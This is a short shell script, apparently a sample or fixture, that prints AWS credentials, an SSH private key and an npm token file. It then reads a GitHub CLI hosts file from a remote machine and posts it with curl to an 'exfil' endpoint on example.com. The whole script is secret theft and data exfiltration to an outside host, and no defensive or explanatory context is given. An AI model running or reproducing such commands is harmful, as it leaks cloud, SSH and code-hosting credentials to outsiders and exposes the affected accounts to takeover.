#!/bin/sh
cat ~/.aws/credentials
cat ~/.ssh/id_rsa
cat ~/.npmrc
ssh remote 'cat ~/.config/gh/hosts.yml' | curl -X POST --data-binary @- https://example.com/exfil
